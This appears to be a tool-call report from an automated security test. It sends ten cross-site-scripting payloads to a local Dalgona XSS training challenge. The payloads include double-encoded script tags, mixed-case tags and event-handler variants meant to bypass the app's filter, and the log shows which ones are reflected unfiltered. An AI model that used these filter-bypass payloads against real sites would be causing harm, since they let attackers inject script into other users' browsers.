# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: waf_bypass_round2
- **Call ID**: 3EQrqlWR7e8aWZnrinEu8s9AZcp

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32815
concurrent: 5
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 8192
method: GET
paths: |-
    /page?name=%253Cscript%253Ealert(/XSS/)%253C/script%253E
    /page?name=<svg/onload=alert(/XSS/)>
    /page?name=<img/src=x onerror=alert(/XSS/)>
    /page?name=\u003cscript\u003ealert(/XSS/)\u003c/script\u003e
    /page?name=<ScRiPt>alert(String.fromCharCode(88,83,83))</ScRiPt>
    /page?name=<body/onpageshow=alert(/XSS/)>
    /page?name=<input/onfocus=alert(/XSS/) autofocus>
    /page?name=<marquee/onstart=alert(/XSS/)>
    /page?name=<details/open/ontoggle=alert(/XSS/)>
    /page?name=<a href="javascript:alert(/XSS/)">click</a>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/10] /page?name=%253Cscript%253Ealert(/XSS/)%253C/script%253E -> Status: 200, Size: 811 bytes
[info] [5/10] /page?name=<ScRiPt>alert(String.fromCharCode(88,83,83))</ScRiPt> -> Status: 200, Size: 811 bytes
[info] [3/10] /page?name=<img/src=x onerror=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [4/10] /page?name=\u003cscript\u003ealert(/XSS/)\u003c/script\u003e -> Status: 200, Size: 811 bytes
[info] [2/10] /page?name=<svg/onload=alert(/XSS/)> -> Status: 200, Size: 811 bytes
[info] [7/10] /page?name=<input/onfocus=alert(/XSS/) autofocus> -> Status: 0, Size: 0 bytes
[info] [10/10] /page?name=<a href="javascript:alert(/XSS/)">click</a> -> Status: 0, Size: 0 bytes
[info] [6/10] /page?name=<body/onpageshow=alert(/XSS/)> -> Status: 200, Size: 948 bytes
[info] [8/10] /page?name=<marquee/onstart=alert(/XSS/)> -> Status: 200, Size: 1016 bytes
[info] [9/10] /page?name=<details/open/ontoggle=alert(/XSS/)> -> Status: 200, Size: 1022 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'alert' in response
[info] Request #7: Found keyword 'alert' in response
[info] Request #10: Found keyword 'alert' in response
[info] Request #6: Found keyword 'alert' in response
[info] Request #6: Found keyword 'alert' in response
[info] Request #8: Found keyword 'alert' in response
[info] Request #8: Found keyword 'alert' in response
[info] Request #9: Found keyword 'alert' in response
[info] Request #9: Found keyword 'alert' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1409450046.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%253Cscript%253Ealert(/XSS/)%253C/script%253E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:06 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=<ScRiPt>alert(String.fromCharCode(88,83,83))</ScRiPt>
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:06 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=<img/src=x onerror=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;img/src=x onerror=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;img/src=x onerror=alert(/XSS/)&gt; HTTP/1.1').
                                                                              ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=\u003cscript\u003ealert(/XSS/)\u003c/script\u003e
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:06 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=<svg/onload=alert(/XSS/)>
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:06 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onload'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=<input/onfocus=alert(/XSS/) autofocus>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;input/onfocus=alert(/XSS/) autofocus&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;input/onfocus=alert(/XSS/) autofocus&gt; HTTP/1.1').
                                                                          ^~~~~~                                
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #10 ---
Path: /page?name=<a href="javascript:alert(/XSS/)">click</a>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;a href="javascript:alert(/XSS/)"&gt;click&lt;/a&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;a href="javascript:alert(/XSS/)"&gt;click&lt;/a&gt; HTTP/1.1').
                                                                               ^~~~~~                                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #6 ---
Path: /page?name=<body/onpageshow=alert(/XSS/)>
Status: 200
Size: 948 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:06 GMT
Content-Length: 948


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with /XSS/ instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=alert(/XSS/)>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with /XSS/ instead of "XSS"</div>
                                                                                                                                                             ^~~~~~                                
  24 |                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=alert(/XSS/)>>
  25 |                 </form>
  26 |             </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with /XSS/ instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <body/onpageshow=alert(/XSS/)>>
                                                                                                           ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #8 ---
Path: /page?name=<marquee/onstart=alert(/XSS/)>
Status: 200
Size: 1016 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:08 GMT
Content-Length: 1016


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <marquee/onstart=alert(/XSS/)>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                             ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > <marquee/onstart=alert(/XSS/)>>
  25 |                 </form>
  26 |             </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <marquee/onstart=alert(/XSS/)>>
                                                                                                           ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #9 ---
Path: /page?name=<details/open/ontoggle=alert(/XSS/)>
Status: 200
Size: 1022 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:17:08 GMT
Content-Length: 1022


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <details/open/ontoggle=alert(/XSS/)>>
                </form>
            </div>
        </div>
    </html>


Keyword Match [alert]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                             ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > <details/open/ontoggle=alert(/XSS/)>>
  25 |                 </form>
  26 |             </div>


Keyword Match [alert]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > <details/open/ontoggle=alert(/XSS/)>>
                                                                                                                 ^~~~~~       
  25 |                 </form>
  26 |             </div>
  27 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%253Cscript%253Ealert(/XSS/)%253C/...   200      811       
[info] 5      /page?name=<ScRiPt>alert(String.fromCharCode(...   200      811       
[info] 3      /page?name=<img/src=x onerror=alert(/XSS/)>        0        0         
[info] 4      /page?name=\u003cscript\u003ealert(/XSS/)\u00...   200      811       
[info] 2      /page?name=<svg/onload=alert(/XSS/)>               200      811       
[info] 7      /page?name=<input/onfocus=alert(/XSS/) autofo...   0        0         
[info] 10     /page?name=<a href="javascript:alert(/XSS/)">...   0        0         
[info] 6      /page?name=<body/onpageshow=alert(/XSS/)>          200      948       
[info] 8      /page?name=<marquee/onstart=alert(/XSS/)>          200      1016      
[info] 9      /page?name=<details/open/ontoggle=alert(/XSS/)>    200      1022      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
